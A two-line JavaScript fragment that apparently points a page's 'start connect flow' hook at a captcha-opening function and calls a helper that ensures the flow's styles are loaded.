window.startConnectFlow = openCaptcha;
ensureFlowStyles();
